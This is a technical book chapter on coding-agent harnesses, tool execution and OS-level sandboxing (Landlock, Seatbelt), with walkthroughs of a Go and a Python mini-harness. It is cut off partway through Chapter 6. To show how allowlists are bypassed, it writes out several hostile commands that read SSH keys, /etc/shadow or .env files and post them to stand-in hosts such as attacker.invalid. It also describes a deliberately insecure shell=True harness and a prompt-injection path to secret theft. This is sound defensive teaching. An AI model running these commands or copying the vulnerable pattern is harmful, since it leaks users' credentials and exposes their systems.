# Volume 4: Agent Harnesses, Tool Execution & Sandboxing

**Series:** *GenAI Engineering for Backend Engineers* (A4 Edition)
**Repository Companion:** `genai-engineering-platform/` (`mini-agent-go/`, `mini-agent-cli/`, `svc-mcp-go/`, `svc-adk-orchestrator-go/`)

---

## Preface: Stripping Away the Magic

If you ask ten backend engineers how a coding agent such as `agy`, Claude Code, Codex CLI, OpenCode, or VS Code Copilot Chat works, nine will describe the model as if it were an autonomous daemon running inside your repository. It is not.

An LLM is a stateless HTTPS RPC endpoint. You send it a JSON payload containing text and tool schemas; it returns JSON containing either assistant text or structured requests to invoke named functions. It has no file descriptors, no current working directory, no `uid`, no shell, and no network stack.

Everything that looks like "agency"—reading files, computing diffs, running `go test -race ./...`, querying an MCP server, or pausing before a destructive command—is implemented in an ordinary user-space program called the **agent harness**. Understanding the harness is the difference between treating coding agents as magic and engineering auditable, sandboxed systems.

---

## Chapter 1: Coding Agents as User-Space Loops

### 1.1 The Core Architecture: A `while` Loop Over Stateless Inference

Every coding agent—whether a terminal CLI (`claude`, `codex`, `opencode`, `agy`) or an IDE host (VS Code Copilot Chat)—is a user-space process running under your OS account (or a child sandbox). Its core engine is a bounded `while` loop around three steps:

1. **Assemble Context:** Build `messages[]` plus `system_instruction` and `tools[]` JSON Schemas.
2. **Invoke Model:** POST `messages[]` over HTTPS (typically SSE/streaming HTTP/2) to `generateContent`, `/v1/responses`, or `/v1/messages`.
3. **Dispatch & Append:** When the response emits `tool_use` / `functionCall` blocks, validate and run them locally, truncate stdout/file bytes, append `tool_result` / `functionResponse` to `messages[]`, and loop until a terminal text turn, `max_steps`, or a policy denial.

```text
+-----------------------------------------------------------------------------+
|                        USER-SPACE AGENT HARNESS                             |
|                     (OS Process: uid=1000, cwd=/repo)                       |
|                                                                             |
|  1. Prompt / CLI Input                                                      |
|     |                                                                       |
|     v                                                                       |
|  2. Context Assembly                                                        |
|     |-- System rules (AGENTS.md / CLAUDE.md)                                |
|     |-- Skill index (SKILL.md frontmatter)                                  |
|     |-- Tool JSON Schemas (Host + IDE + MCP + Cloud)                        |
|     +-- Conversation history (messages[0..N])                               |
|     |                                                                       |
|     v                                                                       |
|  3. HTTPS Inference Request (Stateless LLM API)                             |
|     |                                                                       |
|     +---> [ Model returns finish_reason=STOP (final text) ] ---> Output     |
|     |                                                                       |
|     +---> [ Model emits functionCall(name, args) ]                          |
|             |                                                               |
|             v                                                               |
|  4. Policy & Approval Gate                                                  |
|     |-- Path sandbox / command allowlist / HITL confirmation                |
|     |-- Deny -> return structured error JSON as observation                 |
|     v                                                                       |
|  5. Tool Execution (4 Buckets)                                              |
|     |-- Bucket 1: Host syscalls (open/read/write/fork/execve)               |
|     |-- Bucket 2: IDE bridge / LSP (JSON-RPC to editor host)                |
|     |-- Bucket 3: MCP servers (stdio pipe or Streamable HTTP)               |
|     |-- Bucket 4: Cloud vendor tools (web search / URL fetch)               |
|             |                                                               |
|             v                                                               |
|  6. Output Normalization & Byte Truncation                                  |
|     |-- Cap stdout/files (e.g., 4 KB - 32 KB)                               |
|     |-- Append functionResponse to messages[]                               |
|     +-- Loop to Step 3 (if step < max_steps)                                |
+-----------------------------------------------------------------------------+
```

> NOTE: **The LLM Never Executes Anything** — When the model emits `{"name": "read_file", "arguments": {"path": "go.mod"}}`, it is merely generating tokens that match a JSON Schema you pasted into the prompt. Your Go, Rust, TypeScript, or Python process parses that JSON, decides whether to allow it, runs `os.ReadFile`, and sends the bytes back on the next HTTP request.

### 1.2 Why Tool Loops Grow Quadratically in Tokens

Because inference APIs are stateless, the harness resends the transcript on every turn. If Turn 1 sends 4,000 tokens and a tool returns 2,000 tokens of logs, Turn 2 sends 6,000 input tokens. Over $N$ steps, total input tokens scale quadratically ($O(N^2)$):

$$\text{Total Input Tokens} \approx \sum_{k=1}^{N} \left( S + \sum_{i=1}^{k-1} O_i \right)$$

where $S$ is the static prefix and $O_i$ is the observation at step $i$. Production harnesses bound this cost with **prefix prompt caching** (keeping $S$ byte-identical across turns), **observation truncation** (e.g., 4,000-byte caps in `mini-agent-go` and `mini-agent-cli`), and **context compaction** (pruning or summarizing older turns near 70–80% context capacity).

> CAVEAT: **Compaction Is Lossy State Eviction** — Treat context compaction like an LRU cache eviction in a stateful proxy. If an agent read an exact HMAC token or line number 20 turns ago and compaction summarizes that turn into *"checked policy"*, the model will hallucinate or re-query on turn 21. Always persist critical state in files or structured harness variables outside `messages[]`.

### 1.3 Comparing Five Production Coding Agent Harnesses

Although `agy`, Claude Code, OpenAI Codex CLI, OpenCode, and VS Code Copilot Chat expose different UX surfaces, their underlying harness architectures solve the exact same problems.

| Dimension | Antigravity (`agy`) | Claude Code | OpenAI Codex CLI | OpenCode | VS Code Copilot Chat |
| --- | --- | --- | --- | --- | --- |
| **Execution Host** | CLI + Agent Runtime / Desktop Host | Node.js / Terminal CLI + IDE Extensions | Rust CLI (migrated from TypeScript) | Go / TypeScript Terminal TUI & Client/Server | VS Code Electron Extension Host |
| **Primary Loop** | Multi-turn tool loop + background subagents & workflows | Single-root CLI loop + spawned subagent tasks | Turn-based Responses API loop in local repo | Session-backed multi-provider agent loop | Extension host participant loop (`vscode.lm`) |
| **Instruction Files** | `AGENTS.md`, `SKILL.md` | `CLAUDE.md`, `.claude/skills/*/SKILL.md` | `AGENTS.md` | `AGENTS.md` (and `CLAUDE.md` fallback) | `.github/copilot-instructions.md`, `AGENTS.md` |
| **MCP Config** | User/workspace MCP config | `.mcp.json` / `~/.claude.json` | `~/.codex/config.toml` | `opencode.json` | `.vscode/mcp.json` |
| **OS Sandboxing** | Workspace + command approval & sandbox policies | Seatbelt (macOS) / Bubblewrap-style isolation + permission prompts | Seatbelt (macOS) / Landlock + seccomp (Linux) | Permission prompts + configurable tool policies | Workspace trust + terminal confirmation UX |
| **IDE / LSP Coupling** | IDE bridge / workspace tooling | Optional VS Code / JetBrains extension bridge | Primarily CLI/git-centric (host tools) | LSP client integration inside harness | Native access to VS Code AST, LSP, diagnostics, dirty buffers |

---

## Chapter 2: The Four Buckets of Tools

To the language model, every tool looks identical: a JSON Schema entry inside `tools[]` and a `functionCall` response block. To a backend or security engineer, however, tools divide cleanly into **four distinct execution buckets**, each with a different IPC mechanism, latency profile, failure mode, and blast radius.

```text
                        [ LLM Emits Tool Call JSON ]
                                     |
                                     v
                     +-------------------------------+
                     |    Harness Tool Dispatcher    |
                     +-------------------------------+
                      /         |           |         \
                     /          |           |          \
                    v           v           v           v
           +------------+ +----------+ +----------+ +------------+
           |  Bucket 1  | | Bucket 2 | | Bucket 3 | |  Bucket 4  |
           |    Host    | |   IDE    | |   MCP    | |   Cloud    |
           |  Syscalls  | |  Bridge  | | Servers  | |   Tools    |
           +------------+ +----------+ +----------+ +------------+
           | open/read  | | LSP      | | stdio    | | Web search |
           | write/exec | | buffers  | | HTTP/SSE | | URL fetch  |
           +------------+ +----------+ +----------+ +------------+
                 |             |            |             |
                 v             v            v             v
           Local Disk &    Editor RAM   External DBs   Vendor Egress
           Subprocesses    & AST Index  & Services     & Public Web
```

### 2.1 Bucket 1: Host Syscalls (Built-In Local Tools)

These primitives are compiled directly into the harness: `read_file`, `write_file`, `edit_file`, `list_files`, `glob`, `grep`, and `bash` / `run_command`. Under the hood, they map directly to POSIX syscalls:

- **Filesystem Inspection (`list_files`, `glob`, `grep`):** `openat(2)`, `getdents64(2)`, `statx(2)`, and `read(2)`. Fast walkers honor `.gitignore` so agents skip `node_modules/` or `target/`.
- **Atomic Mutation (`edit_file`, `write_file`):** Search-and-replace or unified-diff edits save tokens over whole-file rewrites and use temp-file + `rename(2)` (plus mtime/hash checks) to prevent torn or stale writes.
- **Process Execution (`bash` / `run_command`):** `fork(2)`/`clone(2)` + `execve(2)` with `pipe(2)` or a PTY (`openpty`). Harnesses enforce deadlines (`context.WithTimeout` in Go, `timeout=` in Python), kill the process group (`killpg` on `-pgid`) so background children cannot leak pipes, and cap stdout/stderr.

### 2.2 Bucket 2: IDE Bridge & Language Server Protocol (LSP)

CLI-only agents rely on `grep` and compiler runs (`go test`, `tsc --noEmit`). IDE-coupled harnesses (VS Code Copilot Chat, or CLI agents paired with an IDE bridge or embedded LSP client) gain **Bucket 2** over local IPC (Unix domain sockets, named pipes, or WebSockets):

- **Unsaved Buffers:** Reads active editor RAM before changes hit disk.
- **LSP Diagnostics (`textDocument/publishDiagnostics`):** Immediate type/lint errors without running a full build.
- **Semantic Navigation (`textDocument/definition`, `textDocument/references`, `workspace/symbol`):** Exact AST/type lookups via `gopls`, `pyright`, or `typescript-language-server`, replacing `grep` guesswork with O(1) symbol queries.

### 2.3 Bucket 3: Model Context Protocol (MCP) Tools

When an agent needs Jira, PagerDuty, PostgreSQL, or internal microservices, compiling every client into every harness does not scale. **MCP** solves this $M \times N$ integration problem with a JSON-RPC 2.0 wire contract over two transports:

1. **`stdio` Transport:** The harness spawns a local child process via `execve` and exchanges newline-delimited JSON-RPC over `stdin`/`stdout` (`stderr` carries logs).
2. **Streamable HTTP Transport:** The harness POSTs JSON-RPC requests to an endpoint (e.g., `http://localhost:8002/mcp` in `svc-mcp-go`) with optional SSE notifications.

MCP separates capabilities into three primitives:

| MCP Primitive | Wire Method | Who Initiates It? | Backend Analogy | Example in `svc-mcp-go` |
| --- | --- | --- | --- | --- |
| **Tools** | `tools/call` | Model-controlled (via harness) | `POST` / RPC mutation or query | `check_escalation_policy`, `create_incident`, `query_service_telemetry` |
| **Resources** | `resources/read` | Application / client-controlled | `GET` read-only URI | `policy://escalation-matrix`, `catalog://services-topology` |
| **Prompts** | `prompts/get` | User-controlled (`/slash` command) | Parameterized server template | `incident-triage-runbook` |

In `svc-mcp-go`, Bucket 3 also hosts **code-level guardrails**: `check_escalation_policy` mints an HMAC-signed `policy_approval_token`, and `create_incident` verifies that token plus an `idempotency_key` in Go before mutating state—returning a structured JSON-RPC error if the model skips policy.

### 2.4 Bucket 4: Cloud / Vendor-Hosted Tools

Tools like `search_web`, URL fetchers, and hosted code interpreters run **inside the model provider's cloud**. They eliminate local scraping setup, but any query string or URL emitted by the model leaves your network perimeter—creating a cross-bucket exfiltration path if a secret read via Bucket 1 (`read_file`) is passed as an argument to Bucket 4 (`search_web`).

### 2.5 Summary Matrix: The Four Tool Buckets

| Property | Bucket 1: Host Syscalls | Bucket 2: IDE Bridge / LSP | Bucket 3: MCP Servers | Bucket 4: Cloud Tools |
| --- | --- | --- | --- | --- |
| **Where Code Runs** | Local host (`uid` of user/sandbox) | Local editor host / LSP daemon | Local child (`stdio`) or remote HTTP service | LLM vendor cloud |
| **Wire / IPC** | Direct syscalls (`open`, `execve`) | JSON-RPC over socket/IPC | JSON-RPC 2.0 (`stdio` or Streamable HTTP) | Vendor HTTPS API (bundled in inference) |
| **Typical Latency** | 0.1 ms – 30 s | 5 ms – 500 ms | 10 ms – 5 s | 500 ms – 10 s |
| **Primary Failure Mode** | Path traversal, hung child procs, destructive `rm` | Stale index, unsaved/disk divergence | Process crash, broken pipe, auth/HMAC failure | Rate limits, vendor egress policy, SSRF/exfil |
| **Blast Radius** | Entire local user account & LAN | Open workspace & editor state | Scoped to MCP server credentials & DBs | External data leakage of prompt/args |

> WARNING: **Unrestricted `bash` Neutralizes MCP Guardrails** — If your harness gives an agent an unsandboxed Bucket 1 shell alongside a policy-gated Bucket 3 MCP server, the model (or a prompt injection inside an issue description) can ignore `create_incident` and run `curl` or `cat .env` directly via `bash`. Security boundaries only hold when the weakest bucket is constrained.

---

## Chapter 3: OS-Level Sandboxing (`Landlock` & `Seatbelt`)

### 3.1 Why User-Space Regex and Allowlists Are Not Security Boundaries

Toy harnesses—including educational MVPs—often validate shell commands by checking string prefixes (`cmd.startswith("go test")`) or blocking substrings like `rm -rf`. In production, user-space string filtering fails against trivial bypasses:

1. **Shell Chaining (`shell=True`):** `git status && cat ~/.ssh/id_rsa` or `ls $(curl http://evil.example)` passes a prefix check.
2. **Interpreter Flags:** `python3 -c ...` or `go test -exec ...` escapes command allowlists.
3. **Symlinks & Children:** A symlink inside `workspace` pointing to `/etc/passwd` defeats lexical prefix checks, and child processes spawned by `make` or `pytest` inherit full user privileges.

The only reliable boundary for arbitrary build/test commands is enforced **by the OS kernel** between `fork()` and `execve()`.

### 3.2 Linux `Landlock` (+ `seccomp-bpf`)

Introduced in Linux 5.13, **Landlock** is an unprivileged, stackable Linux Security Module (LSM). Unlike `chroot` or containers, a harness needs neither `root` nor `CAP_SYS_ADMIN` to restrict itself and its children between `fork()` and `execve()`:

1. **`landlock_create_ruleset(2)`:** Declare handled access rights—filesystem operations (`READ_FILE`, `WRITE_FILE`, `EXECUTE`) and, on ABI v4+ (Linux 6.7+), TCP socket rules (`CONNECT_TCP`, `BIND_TCP`).
2. **`landlock_add_rule(2)`:** Open `O_PATH` directory descriptors and bind path rules: `/usr`, `/lib`, `/bin`, `/etc/ssl` as Read+Execute; `/workspace` as Read+Write+Execute (keeping `.git/hooks` read-only); `/tmp` scoped to a per-run directory.
3. **`prctl(PR_SET_NO_NEW_PRIVS, 1, 0, 0, 0)`:** Block privilege escalation via `setuid` binaries.
4. **`landlock_restrict_self(2)`:** Irrevocably enforce the ruleset on the thread and all descendants across `fork()`/`execve()`.

Paired with **`seccomp-bpf`** (denying `ptrace`, `mount`, `unshare`, `kexec_load`), Landlock yields kernel-enforced isolation in under a millisecond.

### 3.3 macOS `Seatbelt` (`sandbox-exec` / `sandbox_init`)

On macOS, CLI harnesses like Codex CLI enforce Mandatory Access Control via **Seatbelt** (`sandbox-exec -p <profile>` or `sandbox_init`), written in TinyScheme Sandbox Profile Language (SBPL):

```scheme
(version 1)
(deny default)

;; Allow reading system toolchains and libraries
(allow process-exec process-fork)
(allow file-read*
  (subpath "/usr")
  (subpath "/bin")
  (subpath "/System")
  (subpath "/Library"))

;; Allow read/write strictly inside the target repository
(allow file-read* file-write*
  (subpath "/Users/dev/genai-engineering-platform"))

;; Block all outbound TCP/UDP except optional localhost MCP/proxy ports
(deny network-outbound)
(allow network-outbound (remote ip "localhost:8002"))
```

Because the Seatbelt policy lives in the XNU kernel, even if a `pytest` fixture or malicious `Makefile` tries to read `~/.ssh` or `curl` an external IP, the kernel immediately fails the syscall with `EPERM` (`Operation not permitted`).

```text
+-----------------------------------------------------------------------+
|                       HARNESS PROCESS (Unsandboxed)                   |
+-----------------------------------------------------------------------+
                                   |
                                fork()
                                   v
+-----------------------------------------------------------------------+
|                   CHILD PRE-EXEC HOOK (In-Process)                    |
|  Linux: landlock_create_ruleset -> add_rule -> NO_NEW_PRIVS ->        |
|         landlock_restrict_self + seccomp-bpf                          |
|  macOS: sandbox_init(SBPL profile) / sandbox-exec                     |
+-----------------------------------------------------------------------+
                                   |
                          execve("/bin/sh", ...)
                                   v
+-----------------------------------------------------------------------+
|                   KERNEL ENFORCEMENT BOUNDARY                         |
|                                                                       |
|  open("/workspace/go.mod", O_RDONLY) ---------> ALLOWED (fd=3)        |
|  open("/home/dev/.ssh/id_rsa", O_RDONLY) -----> EACCES / EPERM        |
|  connect(external_ip:443) --------------------> EACCES / EPERM        |
+-----------------------------------------------------------------------+
```

### 3.4 Comparing Isolation Layers

| Mechanism | Boundary Type | Symlink & Subshell Safe? | Network Egress Control | Startup Latency | Operational Trade-off |
| --- | --- | --- | --- | --- | --- |
| **User-Space `SafePath` + Allowlist** | Application code | **No** (vulnerable to `shell=True`, symlinks, interpreter flags) | None | ~0 ms | Good as defense-in-depth; never sufficient alone for arbitrary shells |
| **Linux `Landlock` + `seccomp`** | Linux kernel LSM | **Yes** (enforced on resolved inodes & sockets) | ABI v4+ (TCP bind/connect); older kernels need `CLONE_NEWNET` | < 1 ms | Unprivileged; ABI capabilities vary by host kernel version |
| **macOS `Seatbelt` (SBPL)** | XNU kernel MAC | **Yes** | Fine-grained (`remote ip`, `local ip`) | < 2 ms | `sandbox-exec` CLI is marked deprecated by Apple, though still widely used by local harnesses |
| **Containers / MicroVMs (Docker, gVisor, Firecracker)** | Namespaces / Hypervisor | **Yes** | Full virtual NIC / iptables / proxy | 50 ms – 2 s | Strongest multi-tenant isolation; heavier filesystem sync & local toolchain mounting |

> DANGER: **Never Ship `shell=True` + Prefix Allowlists to Production** — As we will inspect in Chapter 6, passing a model-generated string to `subprocess.run(cmd, shell=True)` after a `startswith("ls")` check is trivially bypassed via `ls && curl -d @.env https://attacker.invalid`. Use argument arrays (`exec.Command` / `shell=False`) *and* wrap child execution in Landlock/Seatbelt or a container.

> CAVEAT: **Know Your Kernel ABI Before Relying on Landlock Network Rules** — Filesystem rules landed in Landlock ABI v1 (Linux 5.13), whereas TCP port filtering (`LANDLOCK_ACCESS_NET_CONNECT_TCP`) arrived in ABI v4 (Linux 6.7). If your deployment targets Linux 5.15 or 6.1 LTS kernels, Landlock alone will not block `curl`—pair it with an empty network namespace (`unshare -rn`) or an egress proxy.

---

## Chapter 4: Progressive Disclosure (`AGENTS.md`, `CLAUDE.md`, `.mcp.json`, `SKILL.md`)

### 4.1 The Context Bloat Problem

Suppose your engineering organization maintains 40 microservices, 12 incident runbooks, 25 MCP tools, and 300 pages of docs. Injecting all of it into `system_instruction` at session start fails in three ways:

1. **Cost & Latency Explode:** You pay to process 80,000 tokens before the user even asks *"why is `go test` failing?"*
2. **Attention Degrades:** Irrelevant runbooks crowd out core repo rules (`AGENTS.md`).
3. **Tool Accuracy Drops:** Passing 80 overlapping tool schemas degrades function selection.

Harnesses solve this via **progressive disclosure**—the same principle behind `/etc/profile` (always loaded), `PATH` binaries (indexed metadata), and manpages (loaded on demand).

### 4.2 The Four-Tier Context Stack in This Repository

Look at the root of `genai-engineering-platform/`. It implements all four tiers cleanly, and `svc-adk-orchestrator-go` even exposes them over HTTP at `GET /api/harness/inspect` (`cmd/orchestrator/main.go`):

```text
Turn 0 (Session Boot: ~1.5k - 3k tokens, cached across turns)
+----------------------------------------------------------------------+
| 1. AGENTS.md / CLAUDE.md  (Always loaded into system_instruction)    |
|    - Repo topology (ports 5173, 8000-8003), SDK rules, test commands |
| 2. .mcp.json discovery    (Server capabilities / tool schemas)       |
|    - stdio: svc-mcp-go  |  streamable-http: localhost:8002/mcp       |
| 3. SKILL.md metadata ONLY (name + 1-line description frontmatter)    |
|    - "incident-triage: Progressive-disclosure runbook for SEV1/2..." |
+----------------------------------------------------------------------+
                                   |
        User prompt mentions "SEV1 latency spike in payments"
                                   v
Turn 1 (Lazy Load: +500 tokens only when matched)
+----------------------------------------------------------------------+
| 4. Harness reads .claude/skills/incident-triage/SKILL.md on demand   |
|    - Step 1: POST /router/classify (Gemma)                           |
|    - Step 2: POST /rag/search (Hybrid RAG with acl_group)            |
|    - Step 3: MCP check_escalation_policy -> HMAC approval token      |
|    - Step 4: HITL gate for SEV1                                      |
|    - Step 5: MCP create_incident (idempotency_key + token)           |
+----------------------------------------------------------------------+
                                   |
                                   v
Turn 2+ (Targeted Retrieval & Tool Execution)
+----------------------------------------------------------------------+
| 5. Hybrid RAG (svc-rag-python) & MCP tools fetch only relevant chunks|
+----------------------------------------------------------------------+
```

Let's inspect how each file in the repository participates in this architecture:

1. **`AGENTS.md` (Tool-Agnostic Repo Contract — 20 lines):**
   Lists the five sub-modules (`web-academy/` `:5173`, `svc-rag-python/` `:8001`, `svc-mcp-go/` `:8002`, `svc-adk-orchestrator-go/` `:8000`, `svc-evals-observability-python/` `:8003`) and four invariants: Google SDKs/models only (`gemini-2.5-pro`, `gemini-2.5-flash`, `gemma-3-4b-it`, `text-embedding-004`), code-level guardrails over prompt-only rules, offline-first degradation when `GOOGLE_API_KEY` is unset, and verification before done (`go test -race ./...`, `pytest`, `npm run build`).

2. **`CLAUDE.md` (Client-Specific Entrypoint — 15 lines):**
   Points to `./AGENTS.md` instead of duplicating it, and adds `Makefile` targets (`make test-all`, `make dev`, `make evals`) plus stack conventions (`uv`, Go `cmd/` + `internal/` layout, Tailwind/`Geist` PDF layout).

3. **`.mcp.json` (External Tool Topology — 16 lines):**
   Declares two transports for the incident server: `genai-incident-mcp` (spawns `go run ./cmd/mcp-server --transport=stdio` in `./svc-mcp-go` with `MCP_HMAC_SECRET`) and `genai-incident-mcp-http` (`streamable-http` at `http://localhost:8002/mcp`). Keeping wiring out of `AGENTS.md` lets environments swap `stdio` for remote HTTP without prompt edits.

4. **`.claude/skills/incident-triage/SKILL.md` (Lazy Runbook — 23 lines):**
   Contains YAML frontmatter (`name: incident-triage`, `description: ...`) and a 5-step checklist. At boot, the harness reads **only** the frontmatter (~40 tokens); the body loads on demand when a SEV1/SEV2 outage matches `description`.

### 4.3 Comparing Context & Disclosure Mechanisms

| Artifact | When Loaded | Typical Size | Scope & Purpose | Backend Analogy |
| --- | --- | --- | --- | --- |
| `AGENTS.md` | Every session start (eager) | 0.5 – 4 KB | Cross-harness repo architecture, invariants, build/test commands | `/etc/profile` or service startup config |
| `CLAUDE.md` | Every Claude Code session (eager) | 0.3 – 2 KB | Client-specific shortcuts, pointers to `AGENTS.md` | `~/.bashrc` sourcing `/etc/profile` |
| `.mcp.json` | Session init (handshake) | < 1 KB (plus tool schemas) | Process/HTTP wiring for external MCP servers | `systemd` unit / Kubernetes service manifest |
| `SKILL.md` | Frontmatter eager; body lazy on match | Frontmatter ~50 B; body 1 – 5 KB | Multi-step procedural runbook for specific workflows | `man` page or lazy-loaded plugin |
| Hybrid RAG (`svc-rag-python`) | On-demand per query | Top-$k$ chunks (~1 – 3 KB) | Searching thousands of docs, ADRs, and postmortems with ACLs | Elasticsearch / pgvector search index |

> NOTE: **Keep `AGENTS.md` Short and Falsifiable** — Every line in `AGENTS.md` is paid for on every single turn of every single session. Put concrete commands (`go test -race ./...`), port maps, and architectural invariants there; move multi-step incident procedures into `SKILL.md` and bulky documentation into Hybrid RAG.

---

## Chapter 5: Code Walkthrough 1 — `mini-agent-go/`

`mini-agent-go/` is a zero-dependency Go 1.24 (`go.mod`) MVP showing how a coding-agent harness is constructed from standard-library primitives (`net/http`, `os/exec`, `path/filepath`, `encoding/json`). Its file layout mirrors the Go convention declared in `CLAUDE.md`:

- `mini-agent-go/go.mod` — `module github.com/genai-engineering-platform/mini-agent-go`, `go 1.24`.
- `mini-agent-go/cmd/agent/main.go` — Thin CLI entrypoint parsing `os.Args` and environment variables (`GEMINI_MODEL`, `GOOGLE_API_KEY`) and printing `RunResult` JSON.
- `mini-agent-go/internal/agent/harness.go` — Core `Harness` struct, path/command guardrails, context assembly, and Gemini REST invocation (192 lines).
- `mini-agent-go/internal/agent/harness_test.go` — Unit tests verifying path traversal blocking, shell allowlist enforcement, and offline deterministic execution.

### 5.1 Harness State & Constructor (`harness.go`)

```go
type Harness struct {
    Workspace string
    Model     string
    APIKey    string
    Client    *http.Client
}
```

`NewHarness(workspace, model, apiKey)` resolves `workspace` via `filepath.Abs`, defaults `model` to `"gemini-3.5-flash"`, trims `apiKey`, and sets `&http.Client{Timeout: 25 * time.Second}`. Avoiding package globals lets tests run concurrently with `-race`, and the explicit HTTP timeout prevents stalled model connections from leaking goroutines.

### 5.2 Workspace Path Sandboxing (`SafePath`)

```go
func (h *Harness) SafePath(rel string) (string, error) {
    target := filepath.Clean(filepath.Join(h.Workspace, rel))
    if target != h.Workspace && !strings.HasPrefix(target, h.Workspace+string(os.PathSeparator)) {
        return "", errors.New("path traversal blocked: outside workspace root")
    }
    return target, nil
}
```

`SafePath` appends `os.PathSeparator` to `h.Workspace` before checking `strings.HasPrefix` to prevent sibling-prefix confusion (e.g., `/tmp/repo-secrets/key.txt` matching `/tmp/repo`).

> CAVEAT: **`filepath.Clean` Does Not Resolve Symlinks** — `SafePath` inspects lexical path segments only. If a directory or symlink inside `h.Workspace` points to `/etc/passwd`, `filepath.Clean` stays inside `h.Workspace`, while `os.ReadFile` follows the symlink outside. In a production harness, resolve both `h.Workspace` and the parent/target with `filepath.EvalSymlinks` (or open directories with `os.OpenRoot`, added in Go 1.24, to prevent symlink escapes and TOCTOU races at the kernel fd level).

### 5.3 Token-Budgeted Host Tools (`ListFiles`, `ReadFile`, `RunShellReadonly`)

`ListFiles(subdir)` calls `SafePath`, reads directory entries via `os.ReadDir`, filters out `.git` (which contains thousands of compressed object files useless to a prompt), and returns newline-separated names.

`ReadFile(rel)` calls `SafePath`, reads the file, and enforces a hard byte cap:

```go
const maxBytes = 4000
if len(b) > maxBytes {
    b = b[:maxBytes]
}
```

This 4-line guard prevents a model that opens a 200 MB log file from blowing past the LLM's context window or triggering an OOM/HTTP-413 failure.

`RunShellReadonly(cmd)` illustrates the critical difference between argument-array execution and shell string interpolation:

```go
allowed := []string{"ls", "pwd", "git status", "go test", "go version"}
...
parts := strings.Fields(trimmed)
c := exec.Command(parts[0], parts[1:]...)
c.Dir = h.Workspace
out, err := c.CombinedOutput()
```

Because `exec.Command` invokes `execve` directly on `parts[0]` **without** wrapping the command in `/bin/sh -c`, shell metacharacters such as `;`, `&&`, `|`, and `$(...)` are passed as literal arguments rather than interpreted as command separators.

> CAVEAT: **Allowlist Prefix Checks Still Risk Flag Injection** — Even without `/bin/sh`, `go test` supports flags such as `-exec` (e.g., `go test -exec 'rm -rf ...'`), and `git status` is safe only if `--` or dangerous global `git` flags are not reachable. Production harnesses either wrap execution in Landlock/Seatbelt (Chapter 3) or parse and validate flags explicitly rather than splitting strings with `strings.Fields`.

### 5.4 Context Assembly & Inference Flow (`LoadSystemPrompt` & `Run`)

`LoadSystemPrompt()` reads `filepath.Join(h.Workspace, "AGENTS.md")`, truncates it at `1500` bytes so oversized documentation cannot crowd out user queries, and prepends it as the `system_instruction`.

`Run(prompt)` executes the harness pipeline and records structured `TraceEvent` entries (`Step`, `Action`, `Observation`):

```text
Run(prompt)
  |-- Step 1: ListFiles(".") -> TraceEvent{Step: 1, Action: "list_files"}
  |-- If APIKey == "" -> Mode: "offline-demo" (deterministic CI/local mode)
  +-- If APIKey != "" -> POST /v1beta/models/{model}:generateContent
                           |-- system_instruction: LoadSystemPrompt()
                           |-- contents: prompt + "\n\nWorkspace files:\n" + files
                           +-- TraceEvent{Step: 2, Action: "gemini.generateContent"}
```

Note the architectural boundary in `mini-agent-go/internal/agent/harness.go`: **it is a single-turn grounded pre-fetch MVP, not yet a multi-step `while` loop.** Step 1 pre-fetches `ListFiles(".")`, and Step 2 sends one `generateContent` HTTP call without `tools[]` declarations. Extending it into a full ReAct loop takes three changes: (1) add `"tools": [{"functionDeclarations": [...]}]` to the JSON payload, (2) wrap the HTTP call in `for step := 1; step <= maxSteps; step++`, and (3) dispatch `FunctionCall` parts to `ListFiles`/`ReadFile`/`RunShellReadonly` and append `FunctionResponse` turns until text-only output.

Running `go test -race -v ./...` in `mini-agent-go/` runs `TestSafePathBlocksTraversal`, `TestShellAllowlistBlocksDestructiveCommand`, and `TestRunOfflineDemo`.

---

## Chapter 6: Code Walkthrough 2 — `mini-agent-cli/`

`mini-agent-cli/` (~115 lines in `agent.py`, plus `test_agent.py`) implements the companion Python harness using the official `google-genai` SDK. Comparing it side-by-side with `mini-agent-go/` reveals subtle, high-impact implementation differences.

### 6.1 Symlink-Aware Path Checking (`_safe_path`)

```python
WORKSPACE = Path(os.environ.get("AGENT_WORKSPACE", ".")).resolve()
MODEL = os.environ.get("GEMINI_MODEL", "gemini-3.5-flash")

def _safe_path(rel_path: str) -> Path:
    target = (WORKSPACE / rel_path).resolve()
    if WORKSPACE not in target.parents and target != WORKSPACE:
        raise ValueError(f"Path outside workspace blocked: {rel_path}")
    return target
```

Unlike Go's `filepath.Clean`, Python's `Path.resolve()` **follows symlinks** on disk before comparing `WORKSPACE not in target.parents and target != WORKSPACE`. If an attacker or build script plants a symlink inside `WORKSPACE` pointing to `/etc/passwd`, `target` resolves to `/etc/passwd`, `WORKSPACE` is not in `target.parents`, and `_safe_path` raises `ValueError`.

### 6.2 Tool Functions & SDK Schema Generation

In `mini-agent-cli/agent.py`, the three tools are plain typed Python functions with docstrings:

- `list_files(subdir: str = ".") -> str`: walks `base.iterdir()`, ignores `.git`, sorts relative POSIX paths, and caps at 100 entries.
- `read_file(path: str) -> str`: validates via `_safe_path`, checks `is_file()`, decodes UTF-8 with `errors="replace"`, and slices `[:4000]`.
- `run_shell_readonly(cmd: str) -> str`: checks a prefix allowlist (`("ls", "pwd", "cat", "head", "git status", "pytest", "go test")`), invokes `subprocess.run(cmd, shell=True, cwd=WORKSPACE, capture_output=True, text=True, timeout=15)`, and slices `(res.stdout + res.stderr)[:3000]`.

> DANGER: **Why `shell=True` in `mini-agent-cli/agent.py` Is an Intentional Red Flag** — Look closely at line 45 of `mini-agent-cli/agent.py`: `subprocess.run(cmd, shell=True, ...)`. Because `run_shell_readonly` also checks `cmd.strip().startswith(a)`, an input such as `"ls && cat /etc/shadow"` passes the prefix check and is then handed to `/bin/sh -c`, which executes both commands. In production Python harnesses, **never** combine prefix matching with `shell=True`: parse with `shlex.split(cmd)`, pass `shell=False`, inspect the binary and flags, and wrap the child in Landlock/Seatbelt.

### 6.3 Automatic Function Calling in `google-genai`

Look at how `run_agent(prompt: str, max_steps: int = 4)` in `agent.py` invokes Gemini when `GOOGLE_API_KEY` is set:

```python
response = client.models.generate_content(
    model=MODEL,
    contents=prompt,
    config=types.GenerateContentConfig(
        system_instruction=sys_prompt,
        tools=[list_files, read_file, run_shell_readonly],
        temperature=0.2,
    ),
)
```

Notice the stark contrast with `mini-agent-go`:

1. **Zero Hand-Written Schemas:** Passing Python callables directly to `GenerateContentConfig.tools` lets `google-genai` synthesize JSON Schemas from type hints (`str`), defaults (`"."`), and docstrings.
